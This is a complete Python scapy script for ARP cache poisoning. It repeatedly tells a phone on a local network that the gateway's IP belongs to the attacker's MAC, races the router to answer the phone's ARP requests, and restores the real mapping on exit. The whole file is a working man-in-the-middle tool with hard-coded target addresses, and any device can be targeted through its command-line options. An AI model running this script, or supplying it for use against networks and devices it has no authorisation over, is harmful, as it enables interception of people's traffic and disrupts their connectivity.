"""Reversible ARP poison: point the phone's gateway IP at this host.

Sends an unsolicited ARP reply every second to the phone: 192.168.8.1 is at
our MAC. On exit (timer or Ctrl+C) it re-arms the phone's cache with the real
gateway MAC several times so connectivity returns immediately.

Usage:
    python arp_poison.py --duration 600
"""
from __future__ import annotations

import argparse
import threading
import time

from scapy.all import ARP, Ether, get_if_hwaddr, sendp, sniff

PHONE_IP = "192.168.8.102"
PHONE_MAC = "<WIFI_ADDRESS>"
GW_IP = "192.168.8.1"
GW_MAC = "d8:d8:66:4f:55:00"
IFACE = None  # let scapy pick the route


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--duration", type=int, default=600)
    ap.add_argument("--interval", type=float, default=1.0)
    ap.add_argument("--phone-ip", default=PHONE_IP)
    ap.add_argument("--phone-mac", default=PHONE_MAC)
    ap.add_argument("--gw-ip", default=GW_IP)
    ap.add_argument("--gw-mac", default=GW_MAC)
    args = ap.parse_args()

    our_mac = get_if_hwaddr("Ethernet") if IFACE is None else get_if_hwaddr(IFACE)
    print(f"[*] poisoning {args.phone_ip}: {args.gw_ip} -> {our_mac} for {args.duration}s", flush=True)

    poison = (Ether(dst=args.phone_mac, src=our_mac) /
              ARP(op=2, psrc=args.gw_ip, pdst=args.phone_ip,
                  hwsrc=our_mac, hwdst=args.phone_mac))
    bcast = (Ether(dst="ff:ff:ff:ff:ff:ff", src=our_mac) /
             ARP(op=2, psrc=args.gw_ip, pdst=args.phone_ip,
                 hwsrc=our_mac, hwdst="ff:ff:ff:ff:ff:ff"))
    restore = (Ether(dst=args.phone_mac, src=args.gw_mac) /
               ARP(op=2, psrc=args.gw_ip, pdst=args.phone_ip,
                   hwsrc=args.gw_mac, hwdst=args.phone_mac))

    def responder() -> None:
        """Answer the phone's ARP for the gateway before the router does."""
        while True:
            try:
                pkt = sniff(filter=f"arp and ether src {args.phone_mac}",
                            count=1, timeout=5, store=False)
                if pkt and pkt[0].haslayer(ARP) and pkt[0][ARP].op == 1 \
                        and pkt[0][ARP].pdst == args.gw_ip:
                    sendp(poison, verbose=False)
                    print("[*] answered phone ARP for gateway", flush=True)
            except Exception:
                time.sleep(1)

    threading.Thread(target=responder, daemon=True).start()

    end = time.time() + args.duration
    try:
        while time.time() < end:
            sendp(poison, verbose=False)
            sendp(bcast, verbose=False)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        pass
    finally:
        for _ in range(5):
            sendp(restore, verbose=False)
            time.sleep(0.3)
        print("[*] ARP restored", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
